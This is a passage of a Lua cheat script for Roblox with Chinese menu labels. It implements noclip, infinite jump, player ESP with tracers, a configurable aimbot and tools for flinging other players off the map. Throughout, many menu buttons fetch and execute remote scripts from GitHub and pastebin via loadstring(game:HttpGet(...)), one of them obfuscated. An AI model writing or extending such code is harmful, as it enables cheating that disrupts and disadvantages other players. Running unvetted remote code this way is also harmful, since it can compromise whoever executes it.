    sectionCommon2:Toggle({ Name = "防虚空坠落 (3秒回传)", Value = false, Callback = function(v) voidProtectEnabled = v; updateVoidProtection() end })
    sectionCommon2:Button({ Name = "款飞行", Callback = function() pcall(function() loadstring(game:HttpGet("https://raw.githubusercontent.com/fgyhxrtm-ship-it/gghv/refs/heads/main/%E6%AC%BE%E9%A3%9E%E8%A1%8C.lua"))() end) end })
local noclipEnabled = false
local noclipConn = nil
local noclipSavedCanCollide = {}
local noclipSavedAutoJump = nil

local function noclipApply(char)
    if not char then return end
    for _, part in ipairs(char:GetDescendants()) do
        if part:IsA("BasePart") then
            if noclipSavedCanCollide[part] == nil then
                noclipSavedCanCollide[part] = part.CanCollide
            end
            part.CanCollide = false
            part.CanTouch = false
        end
    end
    local hum = char:FindFirstChildOfClass("Humanoid")
    if hum then
        if noclipSavedAutoJump == nil then
            noclipSavedAutoJump = hum.AutoJumpEnabled
        end
        hum.AutoJumpEnabled = false
    end
end

local function noclipRestore(char)
    if not char then return end
    for _, part in ipairs(char:GetDescendants()) do
        if part:IsA("BasePart") and noclipSavedCanCollide[part] ~= nil then
            part.CanCollide = noclipSavedCanCollide[part]
            part.CanTouch = true
        end
    end
    local hum = char:FindFirstChildOfClass("Humanoid")
    if hum and noclipSavedAutoJump ~= nil then
        hum.AutoJumpEnabled = noclipSavedAutoJump
    end
    noclipSavedCanCollide = {}
    noclipSavedAutoJump = nil
end

local function noclipStart()
    if noclipConn then return end
    noclipConn = RunService.Heartbeat:Connect(function()
        if not noclipEnabled then return end
        local char = LocalPlayer.Character
        if not char then return end
        noclipApply(char)

        local hrp = char:FindFirstChild("HumanoidRootPart")
        local cam = workspace.CurrentCamera
        if not hrp or not cam then return end

        local moveDir = Vector3.zero
        local hum = char:FindFirstChildOfClass("Humanoid")
        if hum then
            moveDir = hum.MoveDirection
        end
        if moveDir.Magnitude < 0.01 then
            local kb = UserInputService:GetFocusedTextBox()
            if not kb then
                local fwd = Vector3.zero
                if UserInputService:IsKeyDown(Enum.KeyCode.W) then fwd = fwd + cam.CFrame.LookVector end
                if UserInputService:IsKeyDown(Enum.KeyCode.S) then fwd = fwd - cam.CFrame.LookVector end
                if UserInputService:IsKeyDown(Enum.KeyCode.A) then fwd = fwd - cam.CFrame.RightVector end
                if UserInputService:IsKeyDown(Enum.KeyCode.D) then fwd = fwd + cam.CFrame.RightVector end
                fwd = Vector3.new(fwd.X, 0, fwd.Z)
                if fwd.Magnitude > 0.01 then moveDir = fwd.Unit end
            end
        end

        if moveDir.Magnitude > 0.01 then
            local speed = hum and hum.WalkSpeed or 16
            local step = moveDir * speed * (1/60)
            hrp.CFrame = hrp.CFrame + step
        end
    end)
end

local function noclipStop()
    if noclipConn then noclipConn:Disconnect(); noclipConn = nil end
    noclipRestore(LocalPlayer.Character)
end

local function updateNoclip()
    if noclipEnabled then noclipStart() else noclipStop() end
end

LocalPlayer.CharacterAdded:Connect(function(char)
    if noclipEnabled then
        task.wait(0.2)
        noclipSavedCanCollide = {}
        noclipSavedAutoJump = nil
        noclipApply(char)
    end
end)

sectionCommon2:Toggle({
    Name = "穿墙模式（永久）",
    Value = false,
    Callback = function(v)
        noclipEnabled = v
        updateNoclip()
    end,
})
    sectionCommon2:Toggle({ Name = "无限跳", Value = false, Callback = function(v) if v then UserInputService.JumpRequest:Connect(function() local char = LocalPlayer.Character; if char then local hum = char:FindFirstChildOfClass("Humanoid"); if hum then hum:ChangeState(Enum.HumanoidStateType.Jumping) end end end) end end })
    sectionCommon2:Button({ Name = "自死", Callback = function() local char = LocalPlayer.Character; if char then local hum = char:FindFirstChildOfClass("Humanoid"); if hum then hum.Health = 0 end end end })
    sectionCommon2:Button({ Name = "视角可提超广角", Callback = function() workspace.CurrentCamera.FieldOfView = 100 end })
    sectionCommon2:Button({ Name = "死亡笔记", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/dingding123hhh/tt/main/%E6%AD%BB%E4%BA%A1%E7%AC%94%E8%AE%B0%20(1).txt"))() end })
    sectionCommon2:Button({ Name = "踏空行走", Callback = function() loadstring(game:HttpGet('https://raw.githubusercontent.com/GhostPlayer352/Test4/main/Float'))() end })
    sectionCommon2:Button({ Name = "铁拳", Callback = function() loadstring(game:HttpGet('https://raw.githubusercontent.com/0Ben1/fe/main/obf_rf6iQURzu1fqrytcnLBAvW34C9N55kS9g9G3CKz086rC47M6632sEd4ZZYB0AYgV.lua.txt'))() end })
    sectionCommon2:Toggle({ Name = "反挂机", Value = false, Callback = function(v) if v then loadstring(game:HttpGet("https://pastebin.com/raw/9fFu43FF"))() end end })
    sectionCommon2:Button({ Name = "汉化", Callback = function() TX = "TX Script"
Script = "全自动翻译"
loadstring(game:HttpGet("https://raw.githubusercontent.com/JsYb666/Item/refs/heads/main/Auto-language"))() end })


    local sectionViewMode = tabCommon:Section({
        Name = "视角模式",
        SubName = "强制第一/第三人称",
        Logo = "83701039519151",
        Collapsible = true,
        Collapsed = true,
    })
    local viewModeState = "off"
    local viewModeConn = nil
    local function applyViewMode(mode)
        local cam = workspace.CurrentCamera
        if not cam then return end
        if mode == "first" then
            LocalPlayer.CameraMode = Enum.CameraMode.LockFirstPerson
        elseif mode == "third" then
            LocalPlayer.CameraMode = Enum.CameraMode.Classic
            LocalPlayer.CameraMinZoomDistance = 8
            LocalPlayer.CameraMaxZoomDistance = 40
        else
            LocalPlayer.CameraMode = Enum.CameraMode.Classic
            LocalPlayer.CameraMinZoomDistance = 0.5
            LocalPlayer.CameraMaxZoomDistance = 400
        end
    end
    local function updateViewMode()
        if viewModeConn then viewModeConn:Disconnect(); viewModeConn = nil end
        if viewModeState == "off" then applyViewMode("off") return end
        applyViewMode(viewModeState)
        viewModeConn = RunService.Heartbeat:Connect(function()
            if viewModeState ~= "off" then applyViewMode(viewModeState) end
        end)
    end
    sectionViewMode:Toggle({
        Name = "强制第一人称",
        Value = false,
        Callback = function(v)
            viewModeState = v and "first" or (viewModeState == "first" and "off" or viewModeState)
            updateViewMode()
        end,
    })
    sectionViewMode:Toggle({
        Name = "强制第三人称",
        Value = false,
        Callback = function(v)
            viewModeState = v and "third" or (viewModeState == "third" and "off" or viewModeState)
            updateViewMode()
        end,
    })


    local sectionESP = tabCommon:Section({ Name = "透视", SubName = "玩家透视", Logo = "83701039519151", Collapsible = true, Collapsed = true })
    local espOutlineEnabled, espFillEnabled, espTracerEnabled = false, false, false
    local showNames, showHealth = false, false
    local tracerColor = Color3.fromRGB(255, 60, 80)
    local fillColor = Color3.fromRGB(255, 0, 40)
    local hasDrawing = (typeof(Drawing) == "table" and Drawing.new ~= nil)
    local espCache = {}
    local tracerLines = {}
    local function getPlayerDisplayName(player)
        if player.DisplayName and player.DisplayName ~= "" then return player.DisplayName end
        return player.Name
    end
    local function ensureHighlight(player, data, character)
        if not character then return end
        if not data.highlight and (espOutlineEnabled or espFillEnabled) then
            local h = Instance.new("Highlight")
            h.Name = "ESP_Highlight"
            h.Adornee = character
            h.Parent = character
            data.highlight = h
        end
        if data.highlight then
            data.highlight.OutlineColor = tracerColor
            data.highlight.OutlineTransparency = espOutlineEnabled and 0 or 1
            data.highlight.FillColor = fillColor
            data.highlight.FillTransparency = espFillEnabled and 0.55 or 1
        end
    end
    local function removeESPFromPlayer(player)
        local data = espCache[player]
        if not data then return end
        if data.charConnection then pcall(function() data.charConnection:Disconnect() end) end
        for _, conn in ipairs(data.connections or {}) do pcall(function() conn:Disconnect() end) end
        if data.highlight then pcall(function() data.highlight:Destroy() end) end
        if data.billboard then pcall(function() data.billboard.Parent = nil end); pcall(function() data.billboard:Destroy() end) end
        if data.tracer then pcall(function() data.tracer:Remove() end) end
        espCache[player] = nil
    end
    local function createESPForPlayer(player)
        if espCache[player] then return end
        local data = { connections = {} }
        espCache[player] = data
        local function onCharacterAdded(character)
            if data.highlight then pcall(function() data.highlight:Destroy() end); data.highlight = nil end
            if data.billboard then pcall(function() data.billboard.Parent = nil end); pcall(function() data.billboard:Destroy() end); data.billboard = nil end
            for _, conn in ipairs(data.connections) do if conn then pcall(function() conn:Disconnect() end) end end
            data.connections = {}
            local humanoid = character:WaitForChild("Humanoid", 5)
            if not humanoid then return end
            local head = character:WaitForChild("Head", 5)
            if not head then return end
            ensureHighlight(player, data, character)
            local billboard = Instance.new("BillboardGui")
            billboard.Name = "ESP_Billboard"
            billboard.Adornee = head
            billboard.Size = UDim2.new(0, 120, 0, 30)
            billboard.StudsOffset = Vector3.new(0, 1.5, 0)
            billboard.AlwaysOnTop = true
            billboard.Enabled = false
            billboard.Parent = head
            local label = Instance.new("TextLabel")
            label.Size = UDim2.new(1, 0, 1, 0)
            label.BackgroundTransparency = 1
            label.TextColor3 = Color3.fromRGB(255, 255, 255)
            label.TextStrokeTransparency = 0
            label.Font = Enum.Font.SourceSansBold
            label.TextSize = 10
            label.Visible = false
            label.Parent = billboard
            data.billboard = billboard
            data.label = label
            local function update()
                if humanoid and humanoid.Parent and head and head.Parent and label and label.Parent then
                    local textParts = {}
                    if showNames then table.insert(textParts, getPlayerDisplayName(player)) end
                    if showHealth then table.insert(textParts, string.format("%d/%d", math.floor(humanoid.Health), math.floor(humanoid.MaxHealth))) end
                    if #textParts > 0 then
                        label.Text = table.concat(textParts, "\n")
                        label.Visible = true
                        billboard.Enabled = true
                    else
                        label.Visible = false
                        billboard.Enabled = false
                    end
                end
            end
            update()
            table.insert(data.connections, humanoid.HealthChanged:Connect(update))
        end
        if player.Character then onCharacterAdded(player.Character) end
        data.charConnection = player.CharacterAdded:Connect(onCharacterAdded)
    end
    local function rebuildAllESP()
        if not espOutlineEnabled and not espFillEnabled and not showNames and not showHealth and not espTracerEnabled then
            for player, _ in pairs(espCache) do removeESPFromPlayer(player) end
            return
        end
        for player, data in pairs(espCache) do
            if data.label and data.billboard then
                local char = player.Character
                if char then
                    local hum = char:FindFirstChildOfClass("Humanoid")
                    local head = char:FindFirstChild("Head")
                    if hum and head then
                        local textParts = {}
                        if showNames then table.insert(textParts, getPlayerDisplayName(player)) end
                        if showHealth then table.insert(textParts, string.format("%d/%d", math.floor(hum.Health), math.floor(hum.MaxHealth))) end
                        if #textParts > 0 then
                            data.label.Text = table.concat(textParts, "\n")
                            data.label.Visible = true
                            data.billboard.Enabled = true
                        else
                            data.label.Visible = false
                            data.billboard.Enabled = false
                        end
                    end
                end
            end
            local char = player.Character
            if char then ensureHighlight(player, data, char) end
        end
        for _, player in ipairs(Players:GetPlayers()) do
            if player ~= LocalPlayer and not espCache[player] then createESPForPlayer(player) end
        end
    end
    Players.PlayerAdded:Connect(function(player)
        if player ~= LocalPlayer then createESPForPlayer(player) end
    end)
    Players.PlayerRemoving:Connect(removeESPFromPlayer)
    local tracerGui = nil
    local function ensureTracerGui()
        if hasDrawing then return end
        if tracerGui and tracerGui.Parent then return end
        local pg = LocalPlayer:WaitForChild("PlayerGui")
        local gui = Instance.new("ScreenGui")
        gui.Name = "ESP_TracerGui"
        gui.ResetOnSpawn = false
        gui.IgnoreGuiInset = true
        gui.DisplayOrder = 5000
        gui.Parent = pg
        tracerGui = gui
    end
    RunService.RenderStepped:Connect(function()
        if not espTracerEnabled then
            if hasDrawing then
                for _, line in pairs(tracerLines) do pcall(function() line.Visible = false end) end
            elseif tracerGui then
                for _, line in ipairs(tracerGui:GetChildren()) do line.Visible = false end
            end
            return
        end
        if not hasDrawing then ensureTracerGui() end
        local cam = workspace.CurrentCamera
        if not cam then return end
        local vp = cam.ViewportSize
        local origin = Vector2.new(vp.X / 2, vp.Y)
        local active = {}
        for _, p in ipairs(Players:GetPlayers()) do
            if p ~= LocalPlayer and p.Character then
                local head = p.Character:FindFirstChild("Head")
                if head then
                    local screen, onScreen = cam:WorldToViewportPoint(head.Position)
                    if onScreen then active[p] = Vector2.new(screen.X, screen.Y) end
                end
            end
        end
        if hasDrawing then
            for p, _ in pairs(espCache) do
                if not active[p] then
                    local line = tracerLines[p]
                    if line then pcall(function() line.Visible = false end) end
                end
            end
            for p, target in pairs(active) do
                local line = tracerLines[p]
                if not line then
                    line = Drawing.new("Line")
                    line.Thickness = 1.5
                    line.Transparency = 1
                    tracerLines[p] = line
                end
                line.From = origin
                line.To = target
                line.Color = tracerColor
                line.Visible = true
            end
        else
            for p, _ in pairs(espCache) do
                if not active[p] then
                    local f = tracerGui:FindFirstChild(tostring(p.UserId))
                    if f then f.Visible = false end
                end
            end
            for p, target in pairs(active) do
                local f = tracerGui:FindFirstChild(tostring(p.UserId))
                if not f then
                    f = Instance.new("Frame")
                    f.Name = tostring(p.UserId)
                    f.AnchorPoint = Vector2.new(0.5, 0.5)
                    f.BorderSizePixel = 0
                    f.BackgroundColor3 = tracerColor
                    f.Parent = tracerGui
                end
                local dx, dy = target.X - origin.X, target.Y - origin.Y
                local len = math.sqrt(dx * dx + dy * dy)
                f.Size = UDim2.new(0, len, 0, 2)
                f.Position = UDim2.new(0, (origin.X + target.X) / 2, 0, (origin.Y + target.Y) / 2)
                f.Rotation = math.deg(math.atan2(dy, dx))
                f.Visible = true
            end
        end
    end)
    sectionESP:Toggle({ Name = "外透（描边）", Value = false, Callback = function(v) espOutlineEnabled = v; rebuildAllESP() end })
    sectionESP:Toggle({ Name = "内透（填充）", Value = false, Callback = function(v) espFillEnabled = v; rebuildAllESP() end })
    sectionESP:Toggle({ Name = "天线（屏幕底到目标）", Value = false, Callback = function(v) espTracerEnabled = v; rebuildAllESP() end })
    sectionESP:Toggle({ Name = "用户名", Value = false, Callback = function(v) showNames = v; rebuildAllESP() end })
    sectionESP:Toggle({ Name = "血量", Value = false, Callback = function(v) showHealth = v; rebuildAllESP() end })

    local sectionAim = tabCommon:Section({ Name = "自瞄区域", SubName = "自动瞄准", Logo = "83701039519151", Collapsible = true, Collapsed = true })
    local aimEnabled = false
    local aimActivation = "始终"
    local aimHitbox = "头部"
    local aimPriority = "准星"
    local aimFOV = 180
    local aimSmooth = 18
    local aimMaxDistance = 1500
    local aimTeamCheck = true
    local aimVisibility = true
    local aimSticky = true
    local aimPrediction = false
    local aimPredictionTime = 10
    local aimInstant = false
    local aimStickyTarget = nil
    local aimMouseDown = { [Enum.UserInputType.MouseButton1] = false, [Enum.UserInputType.MouseButton2] = false }
    local aimFovEnabled = false
    local aimFovCircle = nil
    UserInputService.InputBegan:Connect(function(input, gp)
        if gp then return end
        if aimMouseDown[input.UserInputType] ~= nil then aimMouseDown[input.UserInputType] = true end
    end)
    UserInputService.InputEnded:Connect(function(input)
        if aimMouseDown[input.UserInputType] ~= nil then aimMouseDown[input.UserInputType] = false end
    end)
    local function getAimPart(character)
        local head = character:FindFirstChild("Head")
        local torso = character:FindFirstChild("UpperTorso") or character:FindFirstChild("Torso")
        local root = character:FindFirstChild("HumanoidRootPart")
        if aimHitbox == "头部" then return head or torso or root end
        if aimHitbox == "胸部" then return torso or head or root end
        if aimHitbox == "根部" then return root or torso or head end
        local cam = workspace.CurrentCamera
        if not cam then return head end
        local best, bestDist = nil, math.huge
        for _, part in ipairs({ head, torso, root }) do
            if part then
                local s, on = cam:WorldToViewportPoint(part.Position)
                if on then
                    local d = (Vector2.new(s.X, s.Y) - Vector2.new(cam.ViewportSize.X / 2, cam.ViewportSize.Y / 2)).Magnitude
                    if d < bestDist then bestDist = d; best = part end
                end
            end
        end
        return best or head
    end
    local function isAimActive()
        if not aimEnabled then return false end
        if aimActivation == "始终" then return true end
        if aimActivation == "按住右键" then return aimMouseDown[Enum.UserInputType.MouseButton2] end
        if aimActivation == "按住左键" then return aimMouseDown[Enum.UserInputType.MouseButton1] end
        return false
    end
    local aimHeartbeat = nil
    local function updateAimHeartbeat()
        if aimEnabled and not aimHeartbeat then
            aimHeartbeat = RunService.RenderStepped:Connect(function(dt)
                if not isAimActive() then return end
                local char = LocalPlayer.Character
                local cam = workspace.CurrentCamera
                if not char or not cam then return end
                local localHum = char:FindFirstChildOfClass("Humanoid")
                local localRoot = char:FindFirstChild("HumanoidRootPart")
                if not localHum or not localRoot then return end
                local center = Vector2.new(cam.ViewportSize.X / 2, cam.ViewportSize.Y / 2)
                local candidates = {}
                for _, p in ipairs(Players:GetPlayers()) do
                    if p ~= LocalPlayer and p.Character then
                        local hum = p.Character:FindFirstChildOfClass("Humanoid")
                        local part = getAimPart(p.Character)
                        if hum and part and hum.Health > 0 then
                            local skip = false
                            if aimTeamCheck and p.Team and LocalPlayer.Team and p.Team == LocalPlayer.Team then skip = true end
                            if not skip then
                                local dist = (localRoot.Position - part.Position).Magnitude
                                if dist <= aimMaxDistance then
                                    local screen, on = cam:WorldToViewportPoint(part.Position)
                                    if on then
                                        local delta = Vector2.new(screen.X, screen.Y) - center
                                        local mag = delta.Magnitude
                                        if mag <= aimFOV then
                                            local visible = true
                                            if aimVisibility then
                                                local params = RaycastParams.new()
                                                params.FilterType = Enum.RaycastFilterType.Exclude
                                                params.FilterDescendantsInstances = { char, p.Character }
                                                local ray = workspace:Raycast(cam.CFrame.Position, part.Position - cam.CFrame.Position, params)
                                                if ray then visible = false end
                                            end
                                            if visible then
                                                table.insert(candidates, {
                                                    player = p, part = part, humanoid = hum,
                                                    distance = dist, screen = Vector2.new(screen.X, screen.Y),
                                                    delta = delta, mag = mag,
                                                })
                                            end
                                        end
                                    end
                                end
                            end
                        end
                    end
                end
                if #candidates == 0 then aimStickyTarget = nil return end
                local target = nil
                if aimSticky and aimStickyTarget then
                    for _, c in ipairs(candidates) do
                        if c.player == aimStickyTarget then target = c break end
                    end
                end
                if not target then
                    table.sort(candidates, function(a, b)
                        if aimPriority == "准星" then return a.mag < b.mag end
                        if aimPriority == "距离" then return a.distance < b.distance end
                        if aimPriority == "生命" then return a.humanoid.Health < b.humanoid.Health end
                        return a.mag < b.mag
                    end)
                    target = candidates[1]
                    aimStickyTarget = target.player
                end
                if not target then return end
                local aimPoint = target.part.Position
                if aimPrediction and target.part:IsA("BasePart") then
                    aimPoint = aimPoint + target.part.AssemblyLinearVelocity * (aimPredictionTime / 100)
                end
                local currentCF = cam.CFrame
                local desiredCF = CFrame.lookAt(currentCF.Position, aimPoint)
                if aimInstant then
                    cam.CFrame = desiredCF
                else
                    local alpha = math.clamp((aimSmooth / 60) * (dt * 60), 0, 1)
                    cam.CFrame = currentCF:Lerp(desiredCF, alpha)
                end
            end)
        elseif not aimEnabled and aimHeartbeat then
            aimHeartbeat:Disconnect(); aimHeartbeat = nil
        end
    end
    RunService.RenderStepped:Connect(function()
        local cam = workspace.CurrentCamera
        if not cam then return end
        local center = Vector2.new(cam.ViewportSize.X / 2, cam.ViewportSize.Y / 2)
        if aimFovEnabled then
            if not aimFovCircle then
                if typeof(Drawing) == "table" and Drawing.new then
                    aimFovCircle = Drawing.new("Circle")
                end
            end
            if aimFovCircle then
                aimFovCircle.Position = center
                aimFovCircle.Radius = aimFOV
                aimFovCircle.Color = tracerColor
                aimFovCircle.Thickness = 1.5
                aimFovCircle.Transparency = 1
                aimFovCircle.Visible = true
            end
        elseif aimFovCircle then
            aimFovCircle.Visible = false
        end
    end)
    sectionAim:Button({ Name = "阿尔宙斯同款自瞄", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/dingding123hhh/sgbs/main/%E4%B8%81%E4%B8%81%20%E6%B1%89%E5%8C%96%E8%87%AA%E7%9E%84.txt"))() end })
    sectionAim:Toggle({ Name = "自瞄总开关", Value = false, Callback = function(v) aimEnabled = v; updateAimHeartbeat() end })
local aimActDropdown = sectionAim:Dropdown({
    Name = "触发方式",
    Options = { "始终", "按住右键", "按住左键" },
    Callback = function(v) aimActivation = v end,
})
if aimActDropdown and aimActDropdown.Refresh then
    pcall(function() aimActDropdown.Refresh({ "始终", "按住右键", "按住左键" }) end)
end

local aimHitDropdown = sectionAim:Dropdown({
    Name = "瞄准部位",
    Options = { "头部", "胸部", "根部", "最近" },
    Callback = function(v) aimHitbox = v end,
})
if aimHitDropdown and aimHitDropdown.Refresh then
    pcall(function() aimHitDropdown.Refresh({ "头部", "胸部", "根部", "最近" }) end)
end

local aimPrioDropdown = sectionAim:Dropdown({
    Name = "选择优先级",
    Options = { "准星", "距离", "生命" },
    Callback = function(v) aimPriority = v end,
})
if aimPrioDropdown and aimPrioDropdown.Refresh then
    pcall(function() aimPrioDropdown.Refresh({ "准星", "距离", "生命" }) end)
end
    sectionAim:Slider({ Name = "范围半径", Value = { Min = 30, Max = 600, Default = 180 }, Callback = function(v) aimFOV = tonumber(v) or 180 end })
    sectionAim:Slider({ Name = "跟随速度", Value = { Min = 1, Max = 60, Default = 18 }, Callback = function(v) aimSmooth = tonumber(v) or 18 end })
    sectionAim:Slider({ Name = "最大目标距离", Value = { Min = 50, Max = 5000, Default = 1500 }, Callback = function(v) aimMaxDistance = tonumber(v) or 1500 end })
    sectionAim:Toggle({ Name = "排除同队玩家", Value = true, Callback = function(v) aimTeamCheck = v end })
    sectionAim:Toggle({ Name = "检查场景遮挡", Value = true, Callback = function(v) aimVisibility = v end })
    sectionAim:Toggle({ Name = "保持目标", Value = true, Callback = function(v) aimSticky = v end })
    sectionAim:Toggle({ Name = "移动预测", Value = false, Callback = function(v) aimPrediction = v end })
    sectionAim:Slider({ Name = "预测提前量", Value = { Min = 0, Max = 40, Default = 10 }, Callback = function(v) aimPredictionTime = tonumber(v) or 10 end })
    sectionAim:Toggle({ Name = "直接对准", Value = false, Callback = function(v) aimInstant = v end })
    sectionAim:Toggle({ Name = "显示范围圈", Value = false, Callback = function(v) aimFovEnabled = v end })

    local sectionFling = tabCommon:Section({ Name = "甩飞区域", SubName = "防甩飞相关", Logo = "83701039519151", Collapsible = true, Collapsed = true })
    local antiKnockbackEnabled = false
    local antiKnockbackConn = nil
    sectionFling:Toggle({ Name = "防甩飞（无碰撞箱）", Value = false, Callback = function(v)
        antiKnockbackEnabled = v
        if v then
            if LocalPlayer.Character then
                local root = LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
                if root then root.CanCollide = false end
            end
            if antiKnockbackConn then antiKnockbackConn:Disconnect() end
            antiKnockbackConn = LocalPlayer.CharacterAdded:Connect(function(char)
                if antiKnockbackEnabled then
                    local root = char:WaitForChild("HumanoidRootPart", 5)
                    if root then root.CanCollide = false end
                end
            end)
        else
            if LocalPlayer.Character then
                local root = LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
                if root then root.CanCollide = true end
            end
            if antiKnockbackConn then antiKnockbackConn:Disconnect(); antiKnockbackConn = nil end
        end
    end })
    sectionFling:Button({ Name = "甩飞(先开飞行再开)", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/dingding123hhh/tt/main/%E6%97%8B%E8%BD%AC.lua"))() end })
    sectionFling:Toggle({ Name = "甩飞所有人", Value = false, Callback = function(v)
        if v then loadstring(game:HttpGet("https://pastebin.com/raw/zqyDSUWX"))() end
    end })
    local silentFlingEnabled = false
    local silentFlingPower = 50
    local silentFlingConn = nil
    local silentFlingTargetName = "所有人"
    local function applySilentFling(player, dt)
        if not player or not player.Character then return end
        local hrp = player.Character:FindFirstChild("HumanoidRootPart")
        if not hrp then return end
        local localRoot = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
        local basePos = localRoot and localRoot.Position or Vector3.zero
        local dir = hrp.Position - basePos
        if dir.Magnitude < 0.01 then dir = Vector3.new(0, 1, 0) end
        dir = dir.Unit
        local speed = silentFlingPower * 2
        hrp.CFrame = CFrame.new(hrp.Position + dir * speed * dt) * hrp.CFrame.Rotation
    end
    local function startSilentFling()
        if silentFlingConn then return end
        silentFlingConn = RunService.Heartbeat:Connect(function(dt)
            if not silentFlingEnabled then return end
            if silentFlingTargetName ~= "" and silentFlingTargetName ~= "所有人" then
                local target = Players:FindFirstChild(silentFlingTargetName)
                if target then applySilentFling(target, dt) end
            else
                for _, p in ipairs(Players:GetPlayers()) do
                    if p ~= LocalPlayer then applySilentFling(p, dt) end
                end
            end
        end)
    end
    local function stopSilentFling()
        if silentFlingConn then silentFlingConn:Disconnect(); silentFlingConn = nil end
    end
    sectionFling:Divider({ Name = "静默甩飞（本地视觉）" })
    sectionFling:Toggle({ Name = "静默甩飞", Value = false, Callback = function(v) silentFlingEnabled = v; if v then startSilentFling() else stopSilentFling() end end })
    sectionFling:Slider({ Name = "甩飞力度", Value = { Min = 10, Max = 500, Default = 50 }, Callback = function(v) silentFlingPower = tonumber(v) or 50 end })
    local flingTargetDropdown = sectionFling:Dropdown({ Name = "甩飞目标", Options = { "所有人" }, Callback = function(v) silentFlingTargetName = v end })
    task.spawn(function()
        while true do
            task.wait(3)
            if flingTargetDropdown and flingTargetDropdown.Refresh then
                local list = { "所有人" }
                for _, p in ipairs(Players:GetPlayers()) do
                    if p ~= LocalPlayer then table.insert(list, p.Name) end
                end
                pcall(function() flingTargetDropdown.Refresh(list) end)
            end
        end
    end)

    local tabHorror = Soundify(Window:Tab("恐怖模式", "83701039519151"))
    local sectionHorror = tabHorror:Section({ Name = "恐怖设置", SubName = "心理承受能力差者慎用", Logo = "83701039519151", Collapsible = true, Collapsed = false })
    local skyBlackEnabled = false
    local skyBlackValue = 0
    local skyBlackConn = nil
    local skyBlackSaved = nil
    local function SaveSkyBlackSnapshot() skyBlackSaved = { Brightness = Lighting.Brightness, Ambient = Lighting.Ambient, OutdoorAmbient = Lighting.OutdoorAmbient, ClockTime = Lighting.ClockTime, FogEnd = Lighting.FogEnd, GlobalShadows = Lighting.GlobalShadows } end
    local function RestoreSkyBlackSnapshot() if skyBlackSaved then Lighting.Brightness = skyBlackSaved.Brightness; Lighting.Ambient = skyBlackSaved.Ambient; Lighting.OutdoorAmbient = skyBlackSaved.OutdoorAmbient; Lighting.ClockTime = skyBlackSaved.ClockTime; Lighting.FogEnd = skyBlackSaved.FogEnd; Lighting.GlobalShadows = skyBlackSaved.GlobalShadows; skyBlackSaved = nil end end
    local function ApplySkyBlack() local v = skyBlackValue; local col = Color3.fromRGB(255 - v, 255 - v, 255 - v); Lighting.Ambient = col; Lighting.OutdoorAmbient = col; Lighting.Brightness = math.max(0.05, 2 - (v / 255 * 2)); Lighting.ClockTime = 0; Lighting.FogEnd = 100000; Lighting.GlobalShadows = false end
    sectionHorror:Toggle({ Name = "天空变黑 (持续锁定，不反弹)", Value = false, Callback = function(v) skyBlackEnabled = v; if v then SaveSkyBlackSnapshot(); if not skyBlackConn then skyBlackConn = RunService.Heartbeat:Connect(function() if skyBlackEnabled then ApplySkyBlack() end end) end; ApplySkyBlack() else if skyBlackConn then skyBlackConn:Disconnect(); skyBlackConn = nil end; RestoreSkyBlackSnapshot() end end })
    sectionHorror:Slider({ Name = "变黑程度 (0正常 - 255全黑)", Value = { Min = 0, Max = 255, Default = 0 }, Callback = function(v) skyBlackValue = v; if skyBlackEnabled then ApplySkyBlack() end end })
    local dayNightEnabled = false
    local dayNightConn = nil
    local savedLighting = nil
    local function SaveLightingSnapshot() savedLighting = { ClockTime = Lighting.ClockTime, Brightness = Lighting.Brightness, Ambient = Lighting.Ambient, OutdoorAmbient = Lighting.OutdoorAmbient, FogEnd = Lighting.FogEnd } end
    local function LerpClock(s, t, p) if t < s then t = t + 24 end return (s + (t - s) * p) % 24 end
    local function TweenToNight() if not savedLighting then return end; local sClock = savedLighting.ClockTime; for i = 0, 100 do if not dayNightEnabled then return end; local t = i / 100; Lighting.ClockTime = LerpClock(sClock, 0, t); Lighting.Brightness = savedLighting.Brightness + (0.05 - savedLighting.Brightness) * t; Lighting.Ambient = savedLighting.Ambient:Lerp(Color3.fromRGB(15, 15, 25), t); Lighting.OutdoorAmbient = savedLighting.OutdoorAmbient:Lerp(Color3.fromRGB(8, 8, 18), t); Lighting.FogEnd = savedLighting.FogEnd + (80 - savedLighting.FogEnd) * t; task.wait(0.05) end; if dayNightEnabled and not dayNightConn then dayNightConn = RunService.Heartbeat:Connect(function() if dayNightEnabled then Lighting.ClockTime = 0; Lighting.Brightness = 0.05; Lighting.Ambient = Color3.fromRGB(15, 15, 25); Lighting.OutdoorAmbient = Color3.fromRGB(8, 8, 18); Lighting.FogEnd = 80 end end) end end
    local function TweenToDay() if dayNightConn then dayNightConn:Disconnect(); dayNightConn = nil end; if not savedLighting then return end; local sClock = Lighting.ClockTime; for i = 0, 100 do local t = i / 100; Lighting.ClockTime = LerpClock(sClock, savedLighting.ClockTime, t); Lighting.Brightness = 0.05 + (savedLighting.Brightness - 0.05) * t; Lighting.Ambient = Color3.fromRGB(15, 15, 25):Lerp(savedLighting.Ambient, t); Lighting.OutdoorAmbient = Color3.fromRGB(8, 8, 18):Lerp(savedLighting.OutdoorAmbient, t); Lighting.FogEnd = 80 + (savedLighting.FogEnd - 80) * t; task.wait(0.05) end end
    sectionHorror:Toggle({ Name = "白天变黑天 (平滑过渡+持续锁定)", Value = false, Callback = function(v) dayNightEnabled = v; if v then SaveLightingSnapshot(); task.spawn(TweenToNight) else task.spawn(TweenToDay) end end })
    local horrorFireEnabled = false
    local horrorFireLoop = nil
    local function ClearHorrorFire() for _, obj in ipairs(workspace:GetDescendants()) do if obj:IsA("Fire") and obj.Name == "KuanHorrorFire" then pcall(function() obj:Destroy() end) end end end
    local function IsCharacterPart(part) local m = part.Parent while m and m ~= workspace do if m:IsA("Model") and m:FindFirstChildOfClass("Humanoid") then return true end m = m.Parent end return false end
